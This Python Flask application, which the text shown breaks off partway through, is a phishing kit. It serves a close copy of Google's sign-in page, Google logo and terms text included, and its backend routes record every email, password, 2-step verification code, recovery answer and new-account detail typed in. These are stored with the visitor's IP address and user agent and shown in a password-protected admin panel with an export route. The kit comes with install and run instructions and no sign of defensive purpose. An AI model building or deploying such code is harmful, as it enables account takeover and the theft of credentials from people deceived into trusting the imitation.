#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Google Sign-in page clone + Flask backend that logs every credential.

Install :  pip install flask
Run     :  python app.py
Page    :  http://127.0.0.1:5000
Admin   :  http://127.0.0.1:5000/admin      (basic auth)

Env vars:
  HOST=0.0.0.0  PORT=5000  ADMIN_USER=admin  ADMIN_PASS=<random printed at start>
"""

import collections
import functools
import html
import json
import logging
import os
import secrets
import sys
import threading
from datetime import datetime
from logging.handlers import RotatingFileHandler

from flask import Flask, Response, jsonify, request, send_file

# --------------------------------------------------------------------------- #
# Config
# --------------------------------------------------------------------------- #
HOST = os.environ.get("HOST", "127.0.0.1")
PORT = int(os.environ.get("PORT", "5000"))
DEBUG = os.environ.get("DEBUG", "0") == "1"

ADMIN_USER = os.environ.get("ADMIN_USER", "admin")
ADMIN_PASS = os.environ.get("ADMIN_PASS") or secrets.token_urlsafe(9)

LOG_FILE = os.environ.get("LOG_FILE", "admin_credentials.log")
CAPTURE_FILE = os.environ.get("CAPTURE_FILE", "captures.jsonl")

app = Flask(__name__)

# --------------------------------------------------------------------------- #
# Admin logging
# --------------------------------------------------------------------------- #
logger = logging.getLogger("adminlog")
logger.setLevel(logging.INFO)
logger.propagate = False
_fmt = logging.Formatter("%(message)s")

_fh = RotatingFileHandler(LOG_FILE, maxBytes=2_000_000, backupCount=3, encoding="utf-8")
_fh.setFormatter(_fmt)
_ch = logging.StreamHandler(sys.stdout)
_ch.setFormatter(_fmt)
logger.addHandler(_fh)
logger.addHandler(_ch)

CAPTURES = collections.deque(maxlen=400)
LOCK = threading.Lock()


def client_ip() -> str:
    fwd = request.headers.get("X-Forwarded-For", "")
    if fwd:
        return fwd.split(",")[0].strip()
    return request.remote_addr or "unknown"


def payload() -> dict:
    data = request.get_json(silent=True)
    if isinstance(data, dict):
        src = data
    else:
        src = request.form.to_dict()
    return {str(k): str(v)[:800] for k, v in src.items() if v is not None}


def capture(kind: str, data: dict) -> dict:
    record = {
        "time": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        "kind": kind,
        "ip": client_ip(),
        "ua": (request.headers.get("User-Agent") or "")[:300],
        "data": {k: v for k, v in data.items() if v != ""},
    }

    with LOCK:
        CAPTURES.appendleft(record)
        try:
            with open(CAPTURE_FILE, "a", encoding="utf-8") as fh:
                fh.write(json.dumps(record, ensure_ascii=False) + "\n")
        except OSError as exc:
            logger.info("!! could not write capture file: %s", exc)

    lines = [
        "",
        "=" * 66,
        f"[{kind.upper()}] {record['time']}",
        f"IP : {record['ip']}",
        f"UA : {record['ua'] or '-'}",
    ]
    for key, value in record["data"].items():
        lines.append(f"{key:<12}: {value}")
    lines.append("=" * 66)
    logger.info("\n".join(lines))
    return record


# --------------------------------------------------------------------------- #
# Routes – data intake
# --------------------------------------------------------------------------- #
@app.route("/api/email", methods=["POST"])
def api_email():
    d = payload()
    capture("email", {"email": d.get("email", "")})
    return jsonify(ok=True)


@app.route("/api/login", methods=["POST"])
def api_login():
    d = payload()
    capture("login", {"email": d.get("email", ""), "password": d.get("password", "")})
    return jsonify(ok=True)


@app.route("/api/2sv", methods=["POST"])
def api_2sv():
    d = payload()
    capture("2fa", {"email": d.get("email", ""), "code": d.get("code", "")})
    return jsonify(ok=True)


@app.route("/api/recovery-email", methods=["POST"])
def api_recovery_email():
    d = payload()
    capture("recovery-email", {"value": d.get("value", "")})
    return jsonify(ok=True)


@app.route("/api/recovery-password", methods=["POST"])
def api_recovery_password():
    d = payload()
    capture(
        "recovery-password",
        {"email": d.get("email", ""), "last_password": d.get("last_password", "")},
    )
    return jsonify(ok=True)


@app.route("/api/create", methods=["POST"])
def api_create():
    d = payload()
    capture(
        "create-account",
        {
            "account_type": d.get("account_type", ""),
            "first_name": d.get("first_name", ""),
            "last_name": d.get("last_name", ""),
            "birthday": d.get("birthday", ""),
            "gender": d.get("gender", ""),
            "gmail": d.get("gmail", ""),
            "password": d.get("password", ""),
        },
    )
    return jsonify(ok=True)


@app.route("/api/event", methods=["POST"])
def api_event():
    d = payload()
    capture("event", {"event": d.get("event", ""), "email": d.get("email", "")})
    return jsonify(ok=True)


# --------------------------------------------------------------------------- #
# Admin panel
# --------------------------------------------------------------------------- #
def check_auth() -> bool:
    auth = request.authorization
    return bool(auth and auth.username == ADMIN_USER and auth.password == ADMIN_PASS)


def auth_required(view):
    @functools.wraps(view)
    def wrapper(*args, **kwargs):
        if not check_auth():
            return Response(
                "Authentication required",
                401,
                {"WWW-Authenticate": 'Basic realm="admin", charset="UTF-8"'},
            )
        return view(*args, **kwargs)

    return wrapper


@app.route("/admin")
@auth_required
def admin():
    with LOCK:
        records = list(CAPTURES)

    if records:
        rows = []
        for r in records:
            details = "<br>".join(
                f"<b>{html.escape(k)}</b>: {html.escape(str(v))}"
                for k, v in r["data"].items()
                if v not in (None, "")
            ) or "<i>–</i>"
            rows.append(
                "<tr>"
                f"<td class='mono'>{html.escape(r['time'])}</td>"
                f"<td><span class='badge'>{html.escape(r['kind'])}</span></td>"
                f"<td class='mono'>{html.escape(r['ip'])}</td>"
                f"<td class='mono'>{details}</td>"
                f"<td class='mono ua'>{html.escape(r['ua'] or '-')}</td>"
                "</tr>"
            )
        body = "".join(rows)
    else:
        body = "<tr><td colspan='5' class='empty'>No captures yet — open the sign-in page and submit something.</td></tr>"

    page = (
        ADMIN_TEMPLATE.replace("{{ROWS}}", body)
        .replace("{{COUNT}}", str(len(records)))
        .replace("{{LOG}}", html.escape(LOG_FILE))
    )
    return Response(page, mimetype="text/html")


@app.route("/admin/clear", methods=["POST"])
@auth_required
def admin_clear():
    with LOCK:
        CAPTURES.clear()
    return Response("cleared", mimetype="text/plain")


@app.route("/admin/export", methods=["GET"])
@auth_required
def admin_export():
    if not os.path.exists(CAPTURE_FILE):
        return Response("no capture file yet", 404, mimetype="text/plain")
    return send_file(os.path.abspath(CAPTURE_FILE), as_attachment=True)


@app.route("/admin/api/logs", methods=["GET"])
@auth_required
def admin_api_logs():
    with LOCK:
        return jsonify(records=list(CAPTURES))


# --------------------------------------------------------------------------- #
# The page
# --------------------------------------------------------------------------- #
@app.route("/", methods=["GET"])
def index():
    return Response(PAGE_HTML, mimetype="text/html")


PAGE_HTML = r"""<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Sign in - Google Accounts</title>
  <style>
    :root {
      --bg-outer: #f0f4f9;
      --bg-surface: #ffffff;
      --text-primary: #1f1f1f;
      --text-secondary: #444746;
      --border-color: #747775;
      --border-focus: #0b57d0;
      --error-color: #b3261e;
      --link-color: #0b57d0;
      --btn-bg: #0b57d0;
      --btn-text: #ffffff;
      --btn-hover: #0842a0;
      --menu-bg: #f8fafd;
      --chip-bg: #f0f4f9;
      --chip-border: #c4c7c5;
      --card-radius: 28px;
      --card-padding: 48px 40px 36px;
      --shadow: 0 1px 3px rgba(0, 0, 0, 0.08);
    }

    @media (prefers-color-scheme: dark) {
      :root {
        --bg-outer: #1e1e1e;
        --bg-surface: #0e0e0f;
        --text-primary: #e3e3e3;
        --text-secondary: #c4c7c5;
        --border-color: #8e918f;
        --border-focus: #a8c7fa;
        --error-color: #f2b8b5;
        --link-color: #a8c7fa;
        --btn-bg: #a8c7fa;
        --btn-text: #062e6f;
        --btn-hover: #d3e3fd;
        --menu-bg: #1b1c1d;
        --chip-bg: #1e1f20;
        --chip-border: #444746;
        --shadow: 0 4px 24px rgba(0, 0, 0, 0.45);
      }
    }

    * {
      box-sizing: border-box;
      margin: 0;
      padding: 0;
      font-family: "Google Sans", Roboto, Arial, sans-serif;
    }

    html, body { width: 100%; min-height: 100vh; }

    body {
      background-color: var(--bg-outer);
      color: var(--text-primary);
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      padding: 24px 16px;
      transition: background-color 0.25s ease, color 0.25s ease;
    }

    .viewport-wrapper {
      width: 100%;
      max-width: 450px;
      display: flex;
      flex-direction: column;
      align-items: center;
    }

    .auth-card {
      width: 100%;
      background-color: var(--bg-surface);
      border-radius: var(--card-radius);
      padding: var(--card-padding);
      box-shadow: var(--shadow);
      border: 1px solid rgba(0,0,0,0.05);
      transition: all 0.25s ease;
    }

    @media (max-width: 480px) {
      body { padding: 0; background-color: var(--bg-surface); justify-content: flex-start; }
      .viewport-wrapper { max-width: 100%; min-height: 100vh; justify-content: space-between; }
      .auth-card { border-radius: 0; box-shadow: none; border: none; padding: 40px 24px 24px; flex: 1; }
      .footer { padding: 16px 24px 28px; }
    }

    .logo-wrap { display: flex; justify-content: center; margin-bottom: 16px; }
    .google-logo { height: 26px; width: 26px; display: block; }

    h1 {
      font-size: 24px;
      font-weight: 400;
      line-height: 1.3333;
      margin-bottom: 8px;
      text-align: center;
      letter-spacing: 0;
    }

    .subtitle {
      font-size: 16px;
      line-height: 1.5;
      color: var(--text-secondary);
      text-align: center;
      margin-bottom: 32px;
    }

    .doc-box {
      margin-top: 8px;
      max-height: 240px;
      overflow-y: auto;
      padding: 14px 16px;
      border: 1px solid var(--chip-border);
      background-color: var(--menu-bg);
      border-radius: 12px;
      font-size: 13.5px;
      line-height: 1.6;
      color: var(--text-secondary);
    }

    .doc-box h3 { font-size: 14px; color: var(--text-primary); margin-bottom: 6px; }
    .doc-box p + h3, .doc-box ul + h3 { margin-top: 12px; }
    .doc-box ul { padding-left: 18px; }

    .user-chip {
      display: inline-flex;
      align-items: center;
      gap: 8px;
      margin: 0 auto 24px;
      padding: 4px 12px 4px 6px;
      border: 1px solid var(--chip-border);
      background-color: var(--chip-bg);
      border-radius: 999px;
      font-size: 14px;
      color: var(--text-primary);
      cursor: pointer;
    }

    .user-chip .avatar {
      width: 22px; height: 22px; border-radius: 50%;
      background: var(--btn-bg); color: var(--btn-text);
      display: flex; align-items: center; justify-content: center;
      font-size: 12px; font-weight: 600;
    }

    .view { display: none; animation: fadeIn 0.2s ease; }
    .view.active { display: block; }

    @keyframes fadeIn {
      from { opacity: 0; transform: translateY(4px); }
      to { opacity: 1; transform: translateY(0); }
    }

    .input-group { position: relative; margin-bottom: 8px; }
    .input-row { display: grid; grid-template-columns: repeat(3, 1fr); gap: 10px; }

    .input-field, .select-field {
      width: 100%;
      height: 56px;
      padding: 13px 15px;
      font-size: 16px;
      color: var(--text-primary);
      background: transparent;
      border: 1px solid var(--border-color);
      border-radius: 4px;
      outline: none;
      transition: border-color 0.2s ease, border-width 0.2s ease;
    }

    .select-field option { background-color: var(--bg-surface); color: var(--text-primary); }

    .input-field:focus, .select-field:focus {
      border-color: var(--border-focus);
      border-width: 2px;
      padding: 12px 14px;
    }

    .input-label {
      position: absolute;
      left: 12px;
      top: 50%;
      transform: translateY(-50%);
      background-color: var(--bg-surface);
      padding: 0 4px;
      color: var(--text-secondary);
      font-size: 16px;
      pointer-events: none;
      transition: all 0.16s ease;
    }

    .input-field:focus ~ .input-label,
    .input-field:not(:placeholder-shown) ~ .input-label {
      top: 0;
      font-size: 12px;
      color: var(--border-focus);
    }

    .input-field:not(:focus):not(:placeholder-shown) ~ .input-label {
      color: var(--text-secondary);
    }

    .checkbox-row {
      display: flex;
      align-items: flex-start;
      gap: 10px;
      margin-top: 12px;
      font-size: 14px;
      line-height: 1.45;
      color: var(--text-primary);
      cursor: pointer;
    }

    .checkbox-row input {
      width: 18px; height: 18px; margin-top: 1px;
      accent-color: var(--btn-bg); cursor: pointer; flex-shrink: 0;
    }

    .link {
      color: var(--link-color);
      font-size: 14px;
      font-weight: 500;
      text-decoration: none;
      cursor: pointer;
      display: inline-block;
      background: none;
      border: none;
      padding: 0;
    }

    .link:hover { text-decoration: underline; }

    .guest-note { margin-top: 32px; font-size: 14px; line-height: 1.5; color: var(--text-secondary); }

    .actions {
      margin-top: 40px;
      display: flex;
      align-items: center;
      justify-content: space-between;
      gap: 16px;
      flex-wrap: wrap;
    }

    .btn-next {
      background-color: var(--btn-bg);
      color: var(--btn-text);
      border: none;
      border-radius: 20px;
      padding: 10px 24px;
      font-size: 14px;
      font-weight: 500;
      cursor: pointer;
      transition: background-color 0.2s ease;
      margin-left: auto;
      min-width: 80px;
    }

    .btn-next:hover { background-color: var(--btn-hover); }

    .error-text { color: var(--error-color); font-size: 12px; margin-top: 6px; min-height: 16px; }

    .option-list { display: flex; flex-direction: column; gap: 10px; margin-top: 8px; }

    .option-card {
      display: flex;
      align-items: center;
      justify-content: space-between;
      gap: 12px;
      padding: 14px 16px;
      border: 1px solid var(--border-color);
      background-color: var(--menu-bg);
      border-radius: 12px;
      cursor: pointer;
      font-size: 15px;
      color: var(--text-primary);
      text-align: left;
      transition: border-color 0.15s ease;
      width: 100%;
    }

    .option-card:hover { border-color: var(--border-focus); }

    .account-meta { display: flex; align-items: center; gap: 12px; }
    .account-sub { font-size: 12px; color: var(--text-secondary); margin-top: 2px; }

    .radio-item {
      display: flex;
      align-items: center;
      gap: 12px;
      padding: 12px 14px;
      border: 1px solid var(--border-color);
      border-radius: 8px;
      cursor: pointer;
      font-size: 15px;
      margin-bottom: 8px;
    }

    .radio-item input { accent-color: var(--btn-bg); width: 16px; height: 16px; }

    .footer {
      width: 100%;
      display: flex;
      flex-wrap: wrap;
      align-items: center;
      justify-content: space-between;
      gap: 16px;
      margin-top: 24px;
      padding: 0 4px;
      font-size: 12px;
      color: var(--text-secondary);
    }

    .lang-select {
      background: transparent;
      color: var(--text-primary);
      border: none;
      font-size: 12px;
      cursor: pointer;
      outline: none;
      max-width: 240px;
    }

    .lang-select option { background-color: var(--bg-surface); color: var(--text-primary); }

    .footer-links { display: flex; gap: 24px; }
    .footer-links a { color: var(--text-secondary); text-decoration: none; }
    .footer-links a:hover { color: var(--text-primary); }

    #chipContainer { display: flex; justify-content: center; }
  </style>
</head>
<body>
  <div class="viewport-wrapper">
    <main class="auth-card">
      <div class="logo-wrap">
        <!-- Official Google "G" logo -->
        <svg class="google-logo" viewBox="0 0 48 48" role="img" aria-label="Google" xmlns="http://www.w3.org/2000/svg">
          <path fill="#EA4335" d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.74 9.5 24 9.5z"/>
          <path fill="#4285F4" d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.78 7.18l7.73 6c4.51-4.18 7.09-10.36 7.09-17.65z"/>
          <path fill="#FBBC05" d="M10.53 28.59c-.48-1.45-.76-2.99-.76-4.59s.27-3.14.76-4.59l-7.98-6.19C.92 16.46 0 20.12 0 24c0 3.88.92 7.54 2.56 10.78l7.97-6.19z"/>
          <path fill="#34A853" d="M24 48c6.48 0 11.93-2.13 15.89-5.81l-7.73-6c-2.15 1.45-4.92 2.3-8.16 2.3-6.26 0-11.57-4.22-13.47-9.91l-7.98 6.19C6.51 42.62 14.62 48 24 48z"/>
        </svg>
      </div>

      <h1 id="pageTitle">Sign in</h1>
      <p class="subtitle" id="pageSubtitle">with your Google Account. This account will be available to other Google apps in the browser.</p>
      <div id="chipContainer"></div>

      <div class="form-col">
        <!-- 0. ACCOUNT CHOOSER -->
        <section class="view" id="view-account-chooser">
          <div class="option-list" id="savedAccountsList"></div>
          <div class="option-list" style="margin-top:12px;">
            <button type="button" class="option-card" onclick="goToView('view-signin-email')">
              <span>Use another account</span>
              <span>›</span>
            </button>
            <button type="button" class="option-card" onclick="toggleRemoveMode()">
              <span id="removeModeLabel">Remove an account</span>
              <span>−</span>
            </button>
          </div>
          <div class="actions">
            <button type="button" class="link" onclick="goToView('view-signin-email')">Back</button>
          </div>
        </section>

        <!-- 1. SIGN IN EMAIL -->
        <section class="view active" id="view-signin-email">
          <div class="input-group">
            <input type="text" id="emailInput" class="input-field" placeholder=" " autocomplete="username" inputmode="email" />
            <label for="emailInput" class="input-label">Email or phone</label>
          </div>
          <p class="error-text" id="emailError"></p>
          <div style="margin-top:12px;">
            <button type="button" class="link" onclick="goToView('view-forgot-email')">Forgot email?</button>
            <button type="button" class="link" id="savedLink" style="display:none; margin-left:16px;" onclick="goToView('view-account-chooser')">Choose an account</button>
          </div>

          <div class="guest-note">
            Not your computer? Use a private browsing window to sign in.<br />
            <button type="button" class="link" onclick="goToView('view-guest-mode')">Learn more about using Guest mode</button>
          </div>

          <div class="actions">
            <button type="button" class="link" onclick="goToView('view-create-type')">Create account</button>
            <button type="button" class="btn-next" onclick="handleEmailNext()">Next</button>
          </div>
        </section>

        <!-- 2. SIGN IN PASSWORD -->
        <section class="view" id="view-signin-password">
          <div class="input-group">
            <input type="password" id="passwordInput" class="input-field" placeholder=" " autocomplete="current-password" />
            <label for="passwordInput" class="input-label">Enter your password</label>
          </div>
          <p class="error-text" id="passwordError"></p>

          <label class="checkbox-row">
            <input type="checkbox" onchange="togglePassword('passwordInput', this.checked)" />
            <span>Show password</span>
          </label>

          <div class="actions">
            <div style="display:flex; gap:16px; flex-wrap:wrap;">
              <button type="button" class="link" onclick="goToView('view-forgot-password')">Forgot password?</button>
              <button type="button" class="link" onclick="goToView('view-try-another')">Try another way</button>
            </div>
            <button type="button" class="btn-next" onclick="handlePasswordNext()">Next</button>
          </div>
        </section>

        <!-- 3. 2-STEP VERIFICATION CODE -->
        <section class="view" id="view-2sv-code">
          <div class="input-group">
            <input type="text" id="twoSvInput" class="input-field" placeholder=" " maxlength="8"
                   inputmode="numeric" autocomplete="one-time-code" />
            <label for="twoSvInput" class="input-label">Enter 6-digit code</label>
          </div>
          <p class="error-text" id="twoSvError"></p>
          <button type="button" class="link" onclick="resendCode()">Resend code</button>

          <div class="actions">
            <button type="button" class="link" onclick="goToView('view-try-another')">Try another way</button>
            <button type="button" class="btn-next" onclick="handleTwoSvNext()">Next</button>
          </div>
        </section>

        <!-- 4. TRY ANOTHER WAY -->
        <section class="view" id="view-try-another">
          <div class="option-list">
            <button type="button" class="option-card" onclick="otherWay('passkey')">
              <span>Use your passkey or screen lock</span>
              <span>›</span>
            </button>
            <button type="button" class="option-card" onclick="goToView('view-2sv-code')">
              <span>Enter a 6-digit verification code</span>
              <span>›</span>
            </button>
            <button type="button" class="option-card" onclick="otherWay('phone-prompt')">
              <span>Tap Yes on your phone or tablet</span>
              <span>›</span>
            </button>
            <button type="button" class="option-card" onclick="goToView('view-signin-password')">
              <span>Enter your password instead</span>
              <span>›</span>
            </button>
          </div>
          <div class="actions">
            <button type="button" class="link" onclick="goToView('view-signin-email')">Back</button>
          </div>
        </section>

        <!-- 5. GUEST MODE -->
        <section class="view" id="view-guest-mode">
          <p class="subtitle" style="text-align:left; margin-bottom:24px;">
            Guest mode lets you browse and sign in temporarily without saving activity, cookies, or account info to this device.
          </p>
          <div class="actions">
            <button type="button" class="link" onclick="goToView('view-signin-email')">Back to sign in</button>
            <button type="button" class="btn-next" onclick="guestMode()">Continue as Guest</button>
          </div>
        </section>

        <!-- 6. FORGOT EMAIL -->
        <section class="view" id="view-forgot-email">
          <div class="input-group">
            <input type="text" id="recoveryInput" class="input-field" placeholder=" " />
            <label for="recoveryInput" class="input-label">Phone number or email</label>
          </div>
          <p class="error-text" id="recoveryError"></p>
          <div class="actions">
            <button type="button" class="link" onclick="goToView('view-signin-email')">Back to sign in</button>
            <button type="button" class="btn-next" onclick="handleForgotEmailNext()">Next</button>
          </div>
        </section>

        <!-- 7. FORGOT PASSWORD -->
        <section class="view" id="view-forgot-password">
          <div class="input-group">
            <input type="password" id="lastPassInput" class="input-field" placeholder=" " />
            <label for="lastPassInput" class="input-label">Enter last password you remember</label>
          </div>
          <p class="error-text" id="lastPassError"></p>
          <div class="actions">
            <button type="button" class="link" onclick="goToView('view-try-another')">Try another way</button>
            <button type="button" class="btn-next" onclick="handleForgotPassNext()">Next</button>
          </div>
        </section>

        <!-- 8. CREATE ACCOUNT - CHOOSE TYPE -->
        <section class="view" id="view-create-type">
          <div class="option-list">
            <button type="button" class="option-card" onclick="selectAccountType('Personal use')">
              <span>For my personal use</span>
              <span>›</span>
            </button>
            <button type="button" class="option-card" onclick="selectAccountType('Child')">
              <span>For my child</span>
              <span>›</span>
            </button>
            <button type="button" class="option-card" onclick="selectAccountType('Work or business')">
              <span>For work or my business</span>
              <span>›</span>
            </button>
          </div>
          <div class="actions">
            <button type="button" class="link" onclick="goToView('view-signin-email')">Sign in instead</button>
          </div>
        </section>

        <!-- 9. CREATE ACCOUNT - STEP 1 (NAME) -->
        <section class="view" id="view-create-1">
          <div class="input-group">
            <input type="text" id="firstNameInput" class="input-field" placeholder=" " autocomplete="given-name" />
            <label for="firstNameInput" class="input-label">First name</label>
          </div>
          <div class="input-group" style="margin-top:12px;">
            <input type="text" id="lastNameInput" class="input-field" placeholder=" " autocomplete="family-name" />
            <label for="lastNameInput" class="input-label">Last name (optional)</label>
          </div>
          <p class="error-text" id="create1Error"></p>
          <div class="actions">
            <button type="button" class="link" onclick="goToView('view-create-type')">Back</button>
            <button type="button" class="btn-next" onclick="handleCreateStep1()">Next</button>
          </div>
        </section>

        <!-- 10. CREATE ACCOUNT - STEP 2 (BIRTHDAY & GENDER) -->
        <section class="view" id="view-create-2">
          <div class="input-row">
            <select id="birthMonth" class="select-field" aria-label="Month">
              <option value="">Month</option>
              <option>January</option><option>February</option><option>March</option>
              <option>April</option><option>May</option><option>June</option>
              <option>July</option><option>August</option><option>September</option>
              <option>October</option><option>November</option><option>December</option>
            </select>
            <input type="number" id="birthDay" class="input-field" placeholder="Day" min="1" max="31" />
            <input type="number" id="birthYear" class="input-field" placeholder="Year" min="1900" max="2026" />
          </div>
          <div class="input-group" style="margin-top: 16px;">
            <select id="genderSelect" class="select-field" aria-label="Gender">
              <option value="">Gender</option>
              <option value="Female">Female</option>
              <option value="Male">Male</option>
              <option value="Rather not say">Rather not say</option>
              <option value="Custom">Custom</option>
            </select>
          </div>
          <p class="error-text" id="create2Error"></p>
          <div class="actions">
            <button type="button" class="link" onclick="goToView('view-create-1')">Back</button>
            <button type="button" class="btn-next" onclick="handleCreateStep2()">Next</button>
          </div>
        </section>

        <!-- 11. CREATE ACCOUNT - STEP 3 (GMAIL ADDRESS) -->
        <section class="view" id="view-create-3">
          <div class="radio-list" id="gmailOptions"></div>
          <div class="input-group" id="customGmailWrap" style="display:none; margin-top:14px;">
            <input type="text" id="customGmailInput" class="input-field" placeholder=" " />
            <label for="customGmailInput" class="input-label">Create a Gmail address</label>
          </div>
          <p class="error-text" id="create3Error"></p>
          <div class="actions">
            <button type="button" class="link" onclick="goToView('view-create-2')">Back</button>
            <button type="button" class="btn-next" onclick="handleCreateStep3()">Next</button>
          </div>
        </section>

        <!-- 12. CREATE ACCOUNT - STEP 4 (PASSWORD) -->
        <section class="view" id="view-create-4">
          <div class="input-group">
            <input type="password" id="newPassInput" class="input-field" placeholder=" " autocomplete="new-password" />
            <label for="newPassInput" class="input-label">Password</label>
          </div>
          <div class="input-group" style="margin-top:12px;">
            <input type="password" id="confirmPassInput" class="input-field" placeholder=" " autocomplete="new-password" />
            <label for="confirmPassInput" class="input-label">Confirm</label>
          </div>
          <label class="checkbox-row">
            <input type="checkbox" onchange="toggleDualPassword(this.checked)" />
            <span>Show password</span>
          </label>
          <p class="error-text" id="create4Error"></p>
          <div class="actions">
            <button type="button" class="link" onclick="goToView('view-create-3')">Back</button>
            <button type="button" class="btn-next" onclick="handleCreateStep4()">Next</button>
          </div>
        </section>

        <!-- 13. CREATE ACCOUNT - STEP 5 (PRIVACY & TERMS) -->
        <section class="view" id="view-create-5">
          <div class="doc-box">
            <h3>Google Terms of Service &amp; Privacy Summary</h3>
            <p>Creating a Google Account enables access to Google services subject to standard terms, acceptable use rules, and account security controls.</p>
            <h3>Key Controls</h3>
            <ul>
              <li>Manage privacy settings, activity, and ad preferences in your account.</li>
              <li>Protect access with passwords, passkeys, and 2-Step Verification.</li>
            </ul>
          </div>
          <label class="checkbox-row" style="margin-top:14px;">
            <input type="checkbox" id="agreeCheck" />
            <span>I agree to the Google Terms of Service and Privacy Policy</span>
          </label>
          <p class="error-text" id="create5Error"></p>
          <div class="actions">
            <button type="button" class="link" onclick="goToView('view-create-4')">Back</button>
            <button type="button" class="btn-next" onclick="handleCreateStep5()">I agree</button>
          </div>
        </section>

        <!-- 14. HELP UI -->
        <section class="view" id="view-help">
          <div class="doc-box">
            <h3>Sign in to your Google Account</h3>
            <p>Enter your email address or phone number, then complete password, passkey, or verification steps.</p>
            <h3>Common Troubleshooting</h3>
            <ul>
              <li>Check spelling and caps lock when entering your password.</li>
              <li>Use <strong>Forgot email?</strong> or <strong>Forgot password?</strong> if you cannot access your account.</li>
              <li>Use <strong>Guest mode</strong> on shared or public computers.</li>
            </ul>
          </div>
          <div class="actions">
            <button type="button" class="btn-next" onclick="goBackFromInfo()">Back</button>
          </div>
        </section>

        <!-- 15. PRIVACY UI -->
        <section class="view" id="view-privacy">
          <div class="doc-box">
            <h3>Privacy Policy Overview</h3>
            <p>This interface provides a local UI layout for sign-in and account creation flows. When using real Google services, information is processed according to Google's Privacy Policy.</p>
            <h3>Account &amp; Device Data</h3>
            <ul>
              <li>Sign-in identifiers, security prompts, and recovery options help keep accounts secure.</li>
              <li>Theme and viewport layout adapt automatically to your device settings.</li>
            </ul>
          </div>
          <div class="actions">
            <button type="button" class="btn-next" onclick="goBackFromInfo()">Back</button>
          </div>
        </section>

        <!-- 16. TERMS UI -->
        <section class="view" id="view-terms">
          <div class="doc-box">
            <h3>Terms of Service Overview</h3>
            <p>These terms govern acceptable use, account responsibilities, intellectual property, and service changes when using connected services.</p>
            <h3>Your Responsibilities</h3>
            <ul>
              <li>Keep credentials and verification methods confidential.</li>
              <li>Comply with applicable laws and platform policies.</li>
            </ul>
          </div>
          <div class="actions">
            <button type="button" class="btn-next" onclick="goBackFromInfo()">Back</button>
          </div>
        </section>

        <!-- 17. DONE -->
        <section class="view" id="view-done">
          <p class="subtitle" id="doneMessage" style="margin-top: 8px; text-align:left;"></p>
          <div class="actions">
            <button type="button" class="btn-next" onclick="resetAll()">Start over</button>
          </div>
        </section>
      </div>
    </main>

    <footer class="footer">
      <select class="lang-select" id="langSelect" aria-label="Language" onchange="applyLanguage(this.value)">
        <option value="af">Afrikaans</option>
        <option value="az">azərbaycan</option>
        <option value="id">Indonesia</option>
        <option value="ms">Melayu</option>
        <option value="ca">català</option>
        <option value="cs">čeština</option>
        <option value="da">dansk</option>
        <option value="de">Deutsch</option>
        <option value="et">eesti</option>
        <option value="en-GB">English (United Kingdom)</option>
        <option value="en-US" selected>English (United States)</option>
        <option value="es">español</option>
        <option value="es-419">español (Latinoamérica)</option>
        <option value="eu">euskara</option>
        <option value="fil">Filipino</option>
        <option value="fr">français</option>
        <option value="fr-CA">français (Canada)</option>
        <option value="gl">galego</option>
        <option value="hr">hrvatski</option>
        <option value="zu">isiZulu</option>
        <option value="is">íslenska</option>
        <option value="it">italiano</option>
        <option value="sw">Kiswahili</option>
        <option value="lv">latviešu</option>
        <option value="lt">lietuvių</option>
        <option value="hu">magyar</option>
        <option value="nl">Nederlands</option>
        <option value="no">norsk</option>
        <option value="uz">o'zbek</option>
        <option value="pl">polski</option>
        <option value="pt-BR">português (Brasil)</option>
        <option value="pt-PT">português (Portugal)</option>
        <option value="ro">română</option>
        <option value="sq">shqip</option>
        <option value="sk">slovenčina</option>
        <option value="sl">slovenščina</option>
        <option value="sr-Latn">srpski (latinica)</option>
        <option value="fi">suomi</option>
        <option value="sv">svenska</option>
        <option value="vi">Tiếng Việt</option>
        <option value="tr">Türkçe</option>
        <option value="el">Ελληνικά</option>
        <option value="be">беларуская</option>
        <option value="bg">български</option>
        <option value="ky">кыргызча</option>
        <option value="kk">қазақ тілі</option>
        <option value="mk">македонски</option>
        <option value="mn">монгол</option>
        <option value="ru">русский</option>
        <option value="sr">српски</option>
        <option value="uk">українська</option>
        <option value="ka">ქართული</option>
        <option value="hy">հայերեն</option>
        <option value="he">עברית</option>
        <option value="ur">اردو</option>
        <option value="ar">العربية</option>
        <option value="fa">فارسی</option>
        <option value="am">አማርኛ</option>
        <option value="ne">नेपाली</option>
        <option value="mr">मराठी</option>
        <option value="hi">हिन्दी</option>
        <option value="bn">বাংলা</option>
        <option value="pa">ਪੰਜਾਬੀ</option>
        <option value="gu">ગુજરાતી</option>
        <option value="or">ଓଡ଼ିଆ</option>
        <option value="ta">தமிழ்</option>
        <option value="te">తెలుగు</option>
        <option value="kn">ಕನ್ನಡ</option>
        <option value="ml">മലയാളം</option>
        <option value="si">සිංහල</option>
        <option value="th">ไทย</option>
        <option value="lo">ລາວ</option>
        <option value="my">မြန်မာ</option>
        <option value="km">ខ្មែរ</option>
        <option value="ko">한국어</option>
        <option value="zh-HK">中文（香港）</option>
        <option value="zh-CN">简体中文</option>
        <option value="zh-TW">繁體中文</option>
        <option value="ja">日本語</option>
      </select>

      <div class="footer-links">
        <a href="#" onclick="openInfoView('view-help'); return false;">Help</a>
        <a href="#" onclick="openInfoView('view-privacy'); return false;">Privacy</a>
        <a href="#" onclick="openInfoView('view-terms'); return false;">Terms</a>
      </div>
    </footer>
  </div>

  <script>
    "use strict";

    const state = {
      email: "",
      accountType: "Personal use",
      firstName: "",
      lastName: "",
      chosenGmail: "",
      previousView: "view-signin-email",
      removeMode: false,
      savedAccounts: [
        { name: "Demo User", email: "demo.user@gmail.com" }
      ]
    };

    const viewMeta = {
      "view-account-chooser": { title: "Choose an account", subtitle: "to continue to Google Accounts", showChip: false },
      "view-signin-email": { title: "Sign in", subtitle: "with your Google Account. This account will be available to other Google apps in the browser.", showChip: false },
      "view-signin-password": { title: "Welcome", subtitle: "", showChip: true },
